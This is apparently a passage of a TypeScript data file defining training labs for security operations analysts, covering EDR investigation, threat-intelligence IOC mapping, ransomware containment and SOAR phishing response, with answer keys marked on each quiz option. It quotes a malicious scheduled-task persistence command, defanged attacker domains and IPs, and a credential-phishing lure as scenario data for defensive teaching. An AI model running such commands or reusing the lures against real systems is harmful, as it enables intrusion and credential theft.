          correct: { message: 'Discovery phase identified!', terminalOutput: ['[MITRE] T1033 — System Owner/User Discovery', '[MITRE] T1087.002 — Account Discovery: Domain Account', '[MITRE] T1069.002 — Permission Groups Discovery: Domain Groups'] },
          incorrect: { message: 'Discovery phase missed', riskScoreChange: 5 }
        }
      },
      {
        id: 5,
        phase: 'hands_on',
        title: 'Detect the Persistence Mechanism',
        instruction: 'EDR shows the final process in the chain:\n\nPID 6502: schtasks.exe /create /tn "WindowsHealthCheck" /tr "rundll32.exe update.dll,Main" /sc onlogon\n\nResult: Scheduled task "WindowsHealthCheck" created successfully\nTrigger: Runs every time any user logs on\nAction: Executes the malicious DLL via rundll32\n\nWhat is the impact of this persistence mechanism?',
        validation: {
          type: 'select',
          options: [
            { id: 'persist', label: 'The malware will re-execute every time the system boots or a user logs in — surviving reboots, password changes, and basic cleanup', isCorrect: true },
            { id: 'onetime', label: 'It only runs once and is automatically deleted', isCorrect: false },
            { id: 'harmless', label: 'Scheduled tasks are always legitimate', isCorrect: false },
            { id: 'blocked', label: 'Windows Defender will block it automatically', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! "sc onlogon" = runs at every logon. Even if the user changes their password, the malware persists. Even if the system is rebooted, the scheduled task survives. This is T1053.005 — Scheduled Task/Job. Remediation MUST include removing this task.',
            incorrect: 'Scheduled tasks persist across reboots and logons. With /sc onlogon, this malware re-executes indefinitely until the task is explicitly removed.'
          }
        },
        learningOutcome: 'Understand persistence via scheduled tasks and remediation requirements',
        consequence: {
          correct: { message: 'Persistence identified!', terminalOutput: ['[MITRE] T1053.005 — Scheduled Task/Job', '[REMEDIATION] Must delete: schtasks /delete /tn "WindowsHealthCheck"', '[REMEDIATION] Must remove: C:\\Users\\john.chen\\AppData\\Local\\Temp\\update.dll'] },
          incorrect: { message: 'Persistence missed — malware survives remediation', riskScoreChange: 20 }
        }
      },
      {
        id: 6,
        phase: 'interpret',
        title: 'Build the Complete Attack Chain',
        instruction: 'Map the complete attack to MITRE ATT&CK:\n\n1. Initial Access: T1566.001 — Phishing email with .docm attachment\n2. Execution: T1059.001 — PowerShell (encoded), T1218.011 — Rundll32\n3. Discovery: T1033, T1087.002, T1069.002 — User/group enumeration\n4. Ingress: T1105 — Downloaded malicious DLL\n5. Persistence: T1053.005 — Scheduled task for re-execution\n\nWhat is the RECOMMENDED containment action?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'isolate', label: 'Network isolate WKS-FIN-042 immediately', isCorrect: true },
            { id: 'block_domain', label: 'Block cdn-update[.]xyz at proxy and DNS', isCorrect: true },
            { id: 'check_others', label: 'Search EDR for update.dll or cdn-update[.]xyz on other endpoints', isCorrect: true },
            { id: 'reset_pw', label: 'Reset john.chen credentials (may be compromised)', isCorrect: true },
            { id: 'shutdown', label: 'Hard shutdown the workstation (destroys memory evidence)', isCorrect: false }
          ],
          feedback: {
            correct: 'Comprehensive containment! Isolate, block IOCs, sweep for spread, and reset compromised credentials. Never hard shutdown — you lose memory artifacts.',
            incorrect: 'Containment must be multi-layered: isolate the host, block network IOCs, sweep other endpoints, and reset potentially compromised credentials.'
          }
        },
        learningOutcome: 'Determine comprehensive containment actions from EDR investigation'
      },
      {
        id: 7,
        phase: 'takeaway',
        title: 'EDR Investigation Mastery',
        instruction: 'You completed a full EDR investigation of a multi-stage attack.\n\nSkills demonstrated:\n✓ Read and interpret EDR process trees\n✓ Identify initial access from email → macro chain\n✓ Detect Living-off-the-Land Binary (LOLBin) abuse\n✓ Recognize automated discovery/reconnaissance\n✓ Identify scheduled task persistence\n✓ Map complete attack chain to MITRE ATT&CK\n✓ Determine multi-layered containment actions\n\nRemember: EDR gives you the FULL story. The process tree is your investigation roadmap.',
        learningOutcome: 'Conduct complete EDR investigations from alert to containment',
        terminalOutput: [
          '[LAB] ═══════════════════════════════════════',
          '[LAB] EDR INVESTIGATION — COMPLETE',
          '[LAB] ═══════════════════════════════════════',
          '[LAB] MITRE Coverage: 8 techniques identified',
          '[LAB] Achievement: Endpoint Investigator 🔎'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 13: Threat Intelligence & MITRE ATT&CK
// ═══════════════════════════════════════════════════════════════
export const module13ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m13-threat-intel-deep',
    title: 'Threat Intelligence — IOC Analysis & MITRE ATT&CK Mapping',
    description: 'Receive a threat intelligence report about an active campaign targeting financial services. Extract IOCs, map TTPs to MITRE ATT&CK, assess relevance to AGH, and create actionable detection recommendations.',
    moduleId: 13,
    difficulty: 'intermediate',
    duration: 40,
    objectives: [
      'Extract IOCs from threat intelligence reports',
      'Map adversary TTPs to MITRE ATT&CK framework',
      'Assess threat relevance to your organization',
      'Create actionable detection rules from TI',
      'Use threat intelligence to proactively hunt'
    ],
    prerequisites: ['Module 11: Alert Triage', 'Module 12: EDR'],
    passingScore: 75,
    tags: ['threat-intel', 'mitre', 'iocs', 'ttp-mapping', 'detection'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'Threat Intelligence in the SOC',
        instruction: 'Threat Intelligence (TI) is information about threats that helps you defend proactively. Types:\n\n• STRATEGIC TI — Who targets your industry? (for executives)\n• TACTICAL TI — What TTPs do they use? (for detection engineering)\n• OPERATIONAL TI — What campaigns are active now? (for SOC analysts)\n• TECHNICAL TI — What are the IOCs? (for immediate detection)\n\nAs an L1 analyst, you primarily consume Technical and Operational TI to improve detection and validate alerts.',
        learningOutcome: 'Understand threat intelligence types and their SOC application',
        terminalOutput: [
          '[TI] MISP Feed: Connected',
          '[TI] Active advisories: 12 this week',
          '[TI] Priority for AGH: Financial Services sector targeting',
          '[TI] New advisory received: APT-FIN-12 Campaign Report'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'The Threat Intelligence Report',
        instruction: 'You received this TI report from CERT-In:\n\n═══ ADVISORY: APT-FIN-12 Campaign ═══\nSector: Financial Services (India focus)\nActive Since: January 2024\nThreat Actor: APT-FIN-12 (suspected state-sponsored)\n\nTTPs Observed:\n• Initial Access: Spearphishing emails with .xlsm attachments\n• Execution: VBA macros → PowerShell download cradle\n• C2: HTTPS beaconing to compromised WordPress sites\n• Exfiltration: Data staged in .rar archives, exfiltrated via DNS tunneling\n\nIOCs:\n• Domains: cdn-finance-update[.]com, report-portal[.]xyz\n• IPs: 45.77.134.92, 185.193.38.101\n• File Hashes: a3b2c1d4e5f6... (malicious .xlsm), f6e5d4c3b2a1... (PowerShell loader)\n• Email Subject: "Updated Tax Compliance Requirements 2024"\n\nYour task: Process this report for AGH defense.',
        learningOutcome: 'Read and parse threat intelligence advisories',
        terminalOutput: [
          '[TI] Report: APT-FIN-12 Campaign',
          '[TI] Relevance: HIGH (Financial Services + India)',
          '[TI] IOCs extracted: 6 indicators',
          '[TI] TTPs: 4 phases identified'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Assess Threat Relevance',
        instruction: 'Is this threat relevant to Apex Global Holdings?\n\nAGH Profile:\n• Sector: Financial Services ✓\n• Location: India ✓\n• Email: Microsoft 365 with macro-enabled documents ✓\n• Outbound DNS: Monitored but not filtered ⚠️\n\nRelevance assessment?',
        validation: {
          type: 'select',
          options: [
            { id: 'high', label: 'HIGH — Direct sector match, geography match, and AGH has vulnerable attack surface (macros enabled, DNS not filtered)', isCorrect: true },
            { id: 'medium', label: 'MEDIUM — Generic threat, probably won\'t target AGH', isCorrect: false },
            { id: 'low', label: 'LOW — State-sponsored actors only target government', isCorrect: false },
            { id: 'na', label: 'NOT APPLICABLE — We have antivirus', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Sector + geography + attack surface alignment = HIGH relevance. AGH must take defensive action: block IOCs, check for past hits, and assess macro policies.',
            incorrect: 'When a threat matches your sector, geography, AND you have the vulnerable attack surface (macros, unfiltered DNS), relevance is HIGH regardless of organization size.'
          }
        },
        learningOutcome: 'Assess threat intelligence relevance to your organization'
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Map TTPs to MITRE ATT&CK',
        instruction: 'Map each APT-FIN-12 phase to MITRE ATT&CK:\n\n1. "Spearphishing emails with .xlsm attachments"\n2. "VBA macros → PowerShell download cradle"\n3. "HTTPS beaconing to compromised WordPress sites"\n4. "Data staged in .rar, exfiltrated via DNS tunneling"\n\nSelect ALL correct technique mappings:',
        validation: {
          type: 'multi_select',
          options: [
            { id: 't1566', label: 'T1566.001 — Phishing: Spearphishing Attachment', isCorrect: true },
            { id: 't1059', label: 'T1059.001 — PowerShell Execution', isCorrect: true },
            { id: 't1071', label: 'T1071.001 — Application Layer Protocol: Web (HTTPS C2)', isCorrect: true },
            { id: 't1048', label: 'T1048.003 — Exfiltration Over Alternative Protocol: DNS', isCorrect: true },
            { id: 't1190', label: 'T1190 — Exploit Public-Facing Application', isCorrect: false }
          ],
          feedback: {
            correct: 'Perfect MITRE mapping! Phishing → PowerShell → HTTPS C2 → DNS exfiltration. Each maps to a specific technique with sub-technique.',
            incorrect: 'Map each action to its technique: phishing attachment (T1566.001), PowerShell (T1059.001), HTTPS beaconing (T1071.001), DNS exfiltration (T1048.003).'
          }
        },
        learningOutcome: 'Map adversary TTPs to MITRE ATT&CK framework accurately'
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Create Actionable Detections',
        instruction: 'Based on the IOCs, which SIEM actions should you take IMMEDIATELY?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'block_domains', label: 'Block cdn-finance-update[.]com and report-portal[.]xyz at DNS/proxy', isCorrect: true },
            { id: 'block_ips', label: 'Block 45.77.134.92 and 185.193.38.101 at firewall', isCorrect: true },
            { id: 'search_past', label: 'Search SIEM for historical hits on these IOCs (past 90 days)', isCorrect: true },
            { id: 'email_search', label: 'Search email gateway for subject "Updated Tax Compliance Requirements 2024"', isCorrect: true },
            { id: 'do_nothing', label: 'Just file the report — no immediate action needed', isCorrect: false }
          ],
          feedback: {
            correct: 'Comprehensive! Block IOCs, search for historical compromise (you may already be hit), and check email for the lure. This is how TI becomes actionable.',
            incorrect: 'TI without action is useless. Block IOCs, retroactively search for compromise, and check email for the phishing lure.'
          }
        },
        learningOutcome: 'Convert threat intelligence into actionable defensive measures',
        consequence: {
          correct: { message: 'Proactive defenses deployed!', terminalOutput: ['[DEFENSE] 2 domains blocked at DNS', '[DEFENSE] 2 IPs blocked at firewall', '[SEARCH] Retroactive hunt initiated for past 90 days'] },
          incorrect: { message: 'AGH remains vulnerable to active campaign', riskScoreChange: 20 }
        }
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'Retroactive Hunt Results',
        instruction: 'Your retroactive search found:\n\n• DNS logs show 3 queries to cdn-finance-update[.]com from WKS-HR-022 on March 10 (5 days ago)\n• No email matches for the phishing subject line\n• No firewall hits on the C2 IPs\n\nThe DNS queries suggest WKS-HR-022 may have been compromised through a DIFFERENT vector. What is your next action?',
        validation: {
          type: 'select',
          options: [
            { id: 'investigate', label: 'Immediately investigate WKS-HR-022 via EDR — check process tree around March 10 DNS queries', isCorrect: true },
            { id: 'ignore', label: 'Only 3 queries — probably not important', isCorrect: false },
            { id: 'wait', label: 'Wait for more IOC matches before acting', isCorrect: false },
            { id: 'block_only', label: 'We already blocked the domain, so we\'re safe', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Past DNS queries to a known C2 domain = potential active compromise. The host may have been beaconing for 5 days. EDR investigation is urgent — check what process made those DNS queries and what happened before/after.',
            incorrect: '3 DNS queries to a known C2 domain = the host was communicating with the attacker. Blocking the domain now stops FUTURE communication, but doesn\'t undo 5 days of potential data theft.'
          }
        },
        learningOutcome: 'Use retroactive TI hunting to discover active compromises'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Threat Intelligence Mastery',
        instruction: 'You processed a real threat intelligence report end-to-end.\n\nSkills demonstrated:\n✓ Parse TI advisories and extract IOCs\n✓ Assess relevance based on sector, geography, and attack surface\n✓ Map TTPs to MITRE ATT&CK framework\n✓ Convert TI into actionable blocks and detections\n✓ Retroactively hunt for compromise indicators\n✓ Discover active compromises from TI-driven hunting\n\nThreat intelligence is only valuable when it drives ACTION.',
        learningOutcome: 'Process threat intelligence from report to action',
        terminalOutput: [
          '[LAB] ═══════════════════════════════════════',
          '[LAB] THREAT INTELLIGENCE — COMPLETE',
          '[LAB] ═══════════════════════════════════════',
          '[LAB] Achievement: Intelligence Analyst 🎖️'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 14: Incident Response Lifecycle
// ═══════════════════════════════════════════════════════════════
export const module14ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m14-ir-lifecycle-deep',
    title: 'Incident Response — Ransomware Containment & Recovery',
    description: 'Execute the complete NIST incident response lifecycle for an active ransomware incident. Make time-critical containment decisions, preserve evidence, coordinate with stakeholders, and manage recovery — all under SLA pressure.',
    moduleId: 14,
    difficulty: 'advanced',
    duration: 50,
    objectives: [
      'Execute NIST IR lifecycle phases in real-time',
      'Make rapid containment decisions under pressure',
      'Preserve digital evidence during active incidents',
      'Coordinate IR communication across teams',
      'Document incident timeline for post-incident review'
    ],
    prerequisites: ['Module 11: Alert Triage', 'Module 12: EDR'],
    passingScore: 75,
    tags: ['incident-response', 'ransomware', 'containment', 'nist', 'evidence'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'The NIST Incident Response Framework',
        instruction: 'NIST SP 800-61 defines 4 IR phases:\n\n1. PREPARATION — IR plan, tools, team, communication channels\n2. DETECTION & ANALYSIS — Identify, validate, classify the incident\n3. CONTAINMENT, ERADICATION & RECOVERY — Stop, remove, restore\n4. POST-INCIDENT ACTIVITY — Lessons learned, improve defenses\n\nAt AGH, the IR team follows a tiered response:\n• L1 SOC: Detect and validate → Notify IR team\n• L2/IR: Contain and investigate → Coordinate with IT Ops\n• CISO: Approve business-impacting decisions → External communication',
        learningOutcome: 'Understand NIST IR lifecycle and organizational response structure',
        terminalOutput: [
          '[IR] NIST SP 800-61r2 — Incident Handling Guide',
          '[IR] AGH IR Plan: IRP-2024-v3.1',
          '[IR] IR Team on call: Ravi Kumar (L2), Dr. Mehra (CISO)',
          '[ALERT] ⚠️ CRITICAL ALERT INCOMING...'
        ]
      },
      {
        id: 1,
        phase: 'demo',
        title: 'The Incident Unfolds',
        instruction: 'TIMELINE — The First 15 Minutes:\n\n14:32:15 — EDR Alert: RANSOMWARE-BEHAVIOR on SRV-FIN-02\n         Process: svchost.exe (fake) encrypting files at 200/minute\n         Extension: .xlsx → .LOCKBIT3\n\n14:33:00 — You acknowledge the alert (MTTD = 45 seconds ✓)\n\n14:34:00 — Second EDR alert: Same behavior on SRV-FIN-03\n         Ransomware has SPREAD to a second server\n\n14:35:00 — User reports: "My files have a weird extension and won\'t open"\n\n14:36:00 — Ransom note discovered: "YOUR FILES ARE ENCRYPTED. PAY 50 BTC..."\n\n14:37:00 — SLA clock: 15-minute response SLA started at 14:32\n         You have 10 minutes to contain before SLA breach.\n\nThis is REAL. What do you do?',
        learningOutcome: 'Experience the urgency of a live ransomware incident',
        terminalOutput: [
          '[CRITICAL] 14:32 — RANSOMWARE on SRV-FIN-02',
          '[CRITICAL] 14:34 — SPREAD to SRV-FIN-03',
          '[CRITICAL] 14:36 — Ransom note: LockBit 3.0',
          '[SLA] Response deadline: 14:47 (10 minutes remaining)',
          '[IR] Encryption rate: 200 files/minute per host'
        ]
      },
      {
        id: 2,
        phase: 'hands_on',
        title: 'Containment Decision — Network Isolation',
        instruction: 'Two Finance servers are actively encrypting files. Encryption rate: 200 files/minute PER SERVER.\n\nContainment options:\n\nA) Network isolate both servers (kills all connections, Finance team loses access)\nB) Block only the C2 IP at firewall (less disruptive but ransomware continues locally)\nC) Shut down both servers (stops encryption but destroys memory evidence)\nD) Wait for L2 approval before acting\n\nTime remaining: 8 minutes before SLA breach.',
        validation: {
          type: 'select',
          options: [
            { id: 'isolate', label: 'A) Network isolate BOTH servers immediately — stop lateral spread, preserve evidence in memory', isCorrect: true },
            { id: 'block_c2', label: 'B) Block C2 IP only — less disruption', isCorrect: false },
            { id: 'shutdown', label: 'C) Hard shutdown — stops encryption fastest', isCorrect: false },
            { id: 'wait', label: 'D) Wait for L2 — follow chain of command', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Network isolation stops lateral spread while preserving memory evidence (running processes, encryption keys in RAM). Finance loses access temporarily, but containment is priority. L2 is notified IN PARALLEL, not before action.',
            incorrect: 'Active ransomware = IMMEDIATE isolation. Blocking C2 doesn\'t stop local encryption. Shutdown destroys memory evidence (possible decryption keys). Waiting lets 400+ files/minute get encrypted.'
          }
        },
        learningOutcome: 'Make rapid containment decisions for active ransomware',
        consequence: {
          correct: { message: 'Servers isolated! Lateral spread stopped.', terminalOutput: ['[CONTAINMENT] SRV-FIN-02: ISOLATED', '[CONTAINMENT] SRV-FIN-03: ISOLATED', '[CONTAINMENT] Lateral movement blocked', '[EVIDENCE] Memory artifacts preserved'] },
          incorrect: { message: 'Ransomware spread to 4 more servers', alertsChange: 4, riskScoreChange: 30 }
        }
      },
      {
        id: 3,
        phase: 'hands_on',
        title: 'Evidence Preservation',
        instruction: 'Servers are isolated. L2 (Ravi) is en route.\n\nBefore Ravi arrives, what evidence should you document NOW?',
        validation: {
          type: 'multi_select',
          options: [
            { id: 'timeline', label: 'Timeline: When each alert fired, when you acted, what you observed', isCorrect: true },
            { id: 'iocs', label: 'IOCs: Ransom note content, file extension (.LOCKBIT3), process name (svchost.exe)', isCorrect: true },
            { id: 'scope', label: 'Scope: Which servers affected, which file shares impacted, estimated files encrypted', isCorrect: true },
            { id: 'screenshot', label: 'Screenshots: Ransom note, EDR alerts, process tree', isCorrect: true },
            { id: 'delete_note', label: 'Delete the ransom note to prevent panic', isCorrect: false }
          ],
          feedback: {
            correct: 'Excellent evidence preservation! Timeline, IOCs, scope, and screenshots are all critical for the L2 investigation AND post-incident reporting (including CERT-In).',
            incorrect: 'NEVER delete evidence! Document everything: timeline, IOCs, scope of impact, and take screenshots. This evidence is needed for investigation, recovery, and regulatory reporting.'
          }
        },
        learningOutcome: 'Preserve critical evidence during active incidents'
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Stakeholder Communication',
        instruction: 'Multiple people need to know about this incident. The CISO has a communication protocol:\n\n• L2/IR Team — Technical details, containment status\n• SOC Manager — Incident severity and SLA status\n• IT Operations — Impacted systems and recovery timeline\n• CISO — Business impact and regulatory obligations\n• Legal — CERT-In 6-hour reporting requirement\n\nWho do you notify FIRST?',
        validation: {
          type: 'select',
          options: [
            { id: 'l2_manager', label: 'L2 IR Team AND SOC Manager simultaneously — they need to know NOW to activate the IR plan', isCorrect: true },
            { id: 'ciso', label: 'CISO first — most senior person', isCorrect: false },
            { id: 'legal', label: 'Legal first — CERT-In deadline', isCorrect: false },
            { id: 'it_ops', label: 'IT Ops first — they manage the servers', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! L2/IR and SOC Manager are your immediate notification. They activate the IR plan, which triggers the cascade to CISO, IT Ops, and Legal through established channels. You don\'t skip levels.',
            incorrect: 'Follow the IR communication plan: L1 notifies L2 + SOC Manager. They handle CISO, IT Ops, and Legal escalation. Don\'t skip the chain.'
          }
        },
        learningOutcome: 'Follow IR communication protocols under pressure'
      },
      {
        id: 5,
        phase: 'interpret',
        title: 'Post-Containment Assessment',
        instruction: 'Ravi (L2) has arrived. Here is the incident status:\n\n• SRV-FIN-02: ~12,000 files encrypted before isolation\n• SRV-FIN-03: ~3,000 files encrypted before isolation\n• No other servers impacted (containment successful)\n• Memory dump collected from both servers\n• Ransom demand: 50 BTC (~$2.1M USD)\n• Backup status: Last clean backup 18 hours ago\n\nCERT-In 6-hour clock started at 14:32. Current time: 15:15.\nDeadline: 20:32.\n\nWhat is the recovery plan priority?',
        validation: {
          type: 'select',
          options: [
            { id: 'restore', label: 'Restore from 18-hour backup after full malware eradication — accept 18 hours of data loss as safer than paying ransom', isCorrect: true },
            { id: 'pay', label: 'Pay the ransom to get files back faster', isCorrect: false },
            { id: 'decrypt', label: 'Try to decrypt without paying (waste time if no known decryptor)', isCorrect: false },
            { id: 'rebuild', label: 'Rebuild servers from scratch', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Restore from backup is the standard approach. 18 hours of data loss is significant but acceptable vs. paying ransom (no guarantee, funds crime). Eradicate the malware FIRST, then restore. CERT-In notification must happen in parallel.',
            incorrect: 'Paying ransom funds criminals, provides no guarantee, and may violate sanctions. Backup restoration after eradication is the standard recovery path.'
          }
        },
        learningOutcome: 'Determine recovery strategy for ransomware incidents'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'Incident Response Mastery',
        instruction: 'You executed a complete IR lifecycle for an active ransomware incident.\n\nSkills demonstrated:\n✓ Rapid containment via network isolation (preserve evidence)\n✓ Evidence documentation during active incident\n✓ Stakeholder communication following IR protocols\n✓ CERT-In 6-hour deadline awareness\n✓ Recovery planning (backup > ransom)\n✓ Decision-making under time pressure\n\nKey principle: In IR, speed of containment directly determines damage scope.',
        learningOutcome: 'Execute the complete incident response lifecycle under pressure',
        terminalOutput: [
          '[LAB] ═══════════════════════════════════════',
          '[LAB] INCIDENT RESPONSE — COMPLETE',
          '[LAB] ═══════════════════════════════════════',
          '[LAB] MTTD: 45 seconds | MTTR: 5 minutes',
          '[LAB] Containment: Successful',
          '[LAB] Achievement: Incident Responder 🚨'
        ]
      }
    ]
  }
];

// ═══════════════════════════════════════════════════════════════
// MODULE 15: SOAR & Automation
// ═══════════════════════════════════════════════════════════════
export const module15ExpandedLabs: LabDefinition[] = [
  {
    id: 'lab-m15-soar-playbooks-deep',
    title: 'SOAR Playbook Execution — Automated Phishing Response',
    description: 'Trigger and monitor a SOAR playbook for automated phishing investigation. Understand when automation helps, when human judgment is required, and how to validate automated results before taking action.',
    moduleId: 15,
    difficulty: 'intermediate',
    duration: 35,
    objectives: [
      'Understand SOAR playbook architecture and decision points',
      'Trigger the right playbook for the right incident type',
      'Validate automated analysis results',
      'Identify where human judgment is required',
      'Monitor playbook execution and handle failures'
    ],
    prerequisites: ['Module 11: Alert Triage', 'Module 14: IR'],
    passingScore: 75,
    tags: ['soar', 'automation', 'playbooks', 'phishing-response'],
    steps: [
      {
        id: 0,
        phase: 'concept',
        title: 'SOAR — Automation with Human Oversight',
        instruction: 'SOAR (Security Orchestration, Automation & Response) automates repetitive SOC tasks:\n\n• ORCHESTRATION — Connects tools (SIEM, EDR, TI, Email Gateway, Firewall)\n• AUTOMATION — Executes repeatable steps without human intervention\n• RESPONSE — Takes action based on playbook logic\n\nCRITICAL: SOAR augments analysts, it doesn\'t replace them. Every playbook has "human decision points" where an analyst must validate before destructive actions (blocking, isolation, account lockout).',
        learningOutcome: 'Understand SOAR capabilities and the role of human oversight',
        terminalOutput: [
          '[SOAR] Cortex XSOAR — Connected',
          '[SOAR] Active playbooks: 47',
          '[SOAR] Integrations: SIEM, EDR, Email GW, Firewall, TI, CMDB',
          '[SOAR] Human decision points: Required for containment actions'
        ]
      },
      {
        id: 1,
        phase: 'tool_intro',
        title: 'Phishing Response Playbook Architecture',
        instruction: 'AGH Phishing Response Playbook (PB-PHISH-001):\n\nAUTOMATED STEPS:\n1. Extract email metadata (sender, subject, headers)\n2. Extract URLs and attachments\n3. Check URLs against TI feeds (VirusTotal, URLScan)\n4. Detonate attachments in sandbox\n5. Check email gateway for delivery to other users\n6. Query proxy logs for URL clicks\n\nHUMAN DECISION POINT:\n7. Analyst reviews findings → Classify as TP/FP\n\nAUTOMATED (if TP):\n8. Block sender domain at email gateway\n9. Delete email from all inboxes\n10. Block URLs at proxy\n\nHUMAN DECISION POINT:\n11. Analyst decides if compromised users need password reset\n\nTotal automated time: ~3 minutes vs ~45 minutes manual',
        learningOutcome: 'Understand playbook architecture with automated and human decision steps',
        terminalOutput: [
          '[PLAYBOOK] PB-PHISH-001 loaded',
          '[PLAYBOOK] Automated steps: 6',
          '[PLAYBOOK] Human decision points: 2',
          '[PLAYBOOK] Estimated execution: 3 minutes (automated) + analyst review'
        ]
      },
      {
        id: 2,
        phase: 'guided',
        title: 'Trigger the Playbook',
        instruction: 'User reports a suspicious email:\n\nFrom: security-team@micros0ft-alert[.]com\nSubject: "Action Required: Unusual Sign-in Activity"\nBody: "Click here to verify your account"\nAttachment: None\nURL in body: hxxps://micros0ft-alert[.]com/verify\n\nWhich playbook do you trigger?',
        validation: {
          type: 'select',
          options: [
            { id: 'phishing', label: 'PB-PHISH-001 (Phishing Response) — Reported phishing email with suspicious URL', isCorrect: true },
            { id: 'malware', label: 'PB-MALWARE-001 (Malware Response)', isCorrect: false },
            { id: 'ransomware', label: 'PB-RANSOM-001 (Ransomware Response)', isCorrect: false },
            { id: 'manual', label: 'Skip SOAR — investigate manually', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Reported phishing email with suspicious URL = PB-PHISH-001. The playbook will automatically analyze the email, check the URL, and present findings for your review.',
            incorrect: 'This is a reported phishing email — use the phishing playbook. It\'s designed for exactly this scenario.'
          }
        },
        learningOutcome: 'Select the appropriate SOAR playbook for the incident type'
      },
      {
        id: 3,
        phase: 'demo',
        title: 'Playbook Execution — Automated Analysis',
        instruction: 'PB-PHISH-001 executed. Results in 2 minutes 47 seconds:\n\n═══ AUTOMATED ANALYSIS RESULTS ═══\n\nEMAIL ANALYSIS:\n• Sender: security-team@micros0ft-alert[.]com\n• SPF: FAIL | DKIM: FAIL | DMARC: FAIL\n• Return-Path: bounce@mail-server[.]ru\n• X-Originating-IP: 185.220.101.45 (Known Tor exit node)\n\nURL ANALYSIS:\n• URL: hxxps://micros0ft-alert[.]com/verify\n• Domain age: 3 days old\n• VirusTotal: 12/87 engines flagged as phishing\n• URLScan: Credential harvesting page (mimics Microsoft login)\n\nDELIVERY CHECK:\n• Email delivered to: 23 users across Finance, HR, Legal\n• 3 users clicked the link (proxy logs confirm)\n\nSANDBOX: No attachments to detonate\n\n⏸️ HUMAN DECISION POINT: Review findings and classify.',
        learningOutcome: 'Interpret SOAR playbook automated analysis output',
        terminalOutput: [
          '[SOAR] PB-PHISH-001 — Step 1-6 COMPLETE',
          '[SOAR] Execution time: 2m 47s',
          '[SOAR] ⏸️ AWAITING ANALYST DECISION',
          '[SOAR] SPF: FAIL | DKIM: FAIL | Domain: 3 days old',
          '[SOAR] 23 recipients | 3 clicked | Credential harvesting confirmed'
        ]
      },
      {
        id: 4,
        phase: 'hands_on',
        title: 'Human Decision Point #1 — Classification',
        instruction: 'SOAR is paused, waiting for your classification.\n\nEvidence summary:\n• SPF/DKIM/DMARC: All FAIL\n• Sender domain: 3 days old, typosquatting "microsoft"\n• Origin: Tor exit node\n• URL: Credential harvesting (fake Microsoft login)\n• 3 users clicked the link\n\nYour classification will determine the next automated actions (block domain, delete emails, block URL).\n\nClassification?',
        validation: {
          type: 'select',
          options: [
            { id: 'tp', label: 'TRUE POSITIVE — Confirmed phishing campaign. Approve automated containment (block domain, delete emails, block URL).', isCorrect: true },
            { id: 'fp', label: 'FALSE POSITIVE — Legitimate Microsoft email', isCorrect: false },
            { id: 'btp', label: 'BENIGN TP — Suspicious but authorized', isCorrect: false },
            { id: 'hold', label: 'HOLD — Need more investigation', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! All evidence confirms phishing: failed authentication, typosquatting, Tor origin, credential harvesting page. Approving containment triggers automated blocking within seconds — 15x faster than manual.',
            incorrect: 'SPF/DKIM fail + typosquatting + Tor + credential harvesting = unambiguous phishing. Approve containment to protect the 20 users who haven\'t clicked yet.'
          }
        },
        learningOutcome: 'Make classification decisions at SOAR human decision points',
        consequence: {
          correct: { message: 'Containment approved!', terminalOutput: ['[SOAR] ✓ Classification: TRUE POSITIVE', '[SOAR] Executing automated containment...', '[SOAR] ✓ Domain blocked at email gateway', '[SOAR] ✓ Emails deleted from 23 inboxes', '[SOAR] ✓ URL blocked at proxy'] },
          incorrect: { message: 'More users clicking phishing link', riskScoreChange: 15 }
        }
      },
      {
        id: 5,
        phase: 'hands_on',
        title: 'Human Decision Point #2 — Compromised Users',
        instruction: 'SOAR reached the second decision point:\n\n3 users clicked the phishing link:\n• user1: Visited page, NO credential submission detected (proxy shows GET only)\n• user2: Submitted credentials (proxy shows POST with form data)\n• user3: Submitted credentials (proxy shows POST with form data)\n\nAction required: Which users need password resets?',
        validation: {
          type: 'select',
          options: [
            { id: 'clicked_submitted', label: 'user2 and user3 (submitted credentials) — IMMEDIATE password reset + MFA re-enrollment. user1 gets advisory email only.', isCorrect: true },
            { id: 'all_three', label: 'All 3 who clicked — reset everyone', isCorrect: false },
            { id: 'all_23', label: 'All 23 recipients — reset entire distribution', isCorrect: false },
            { id: 'none', label: 'No resets needed — we blocked the domain', isCorrect: false }
          ],
          feedback: {
            correct: 'Correct! Only users who SUBMITTED credentials are compromised. user1 visited but didn\'t enter credentials — advisory only. Proportionate response prevents unnecessary business disruption.',
            incorrect: 'Differentiate: visiting a page ≠ submitting credentials. user1 didn\'t enter credentials (GET only). user2 and user3 submitted form data (POST) — their passwords are compromised.'
          }
        },
        learningOutcome: 'Make proportionate containment decisions based on evidence granularity'
      },
      {
        id: 6,
        phase: 'takeaway',
        title: 'SOAR Playbook Mastery',
        instruction: 'You executed a SOAR playbook end-to-end with human decision points.\n\nKey lessons:\n✓ SOAR automates repeatable steps (3 minutes vs 45 minutes manual)\n✓ Human decision points prevent destructive auto-actions\n✓ Validate automated results before approving containment\n✓ Proportionate response based on evidence (clicked ≠ compromised)\n✓ SOAR augments, never replaces, analyst judgment\n\nAutomation speed + human judgment = optimal SOC response.',
        learningOutcome: 'Execute SOAR playbooks with appropriate human oversight',
        terminalOutput: [
          '[LAB] ═══════════════════════════════════════',
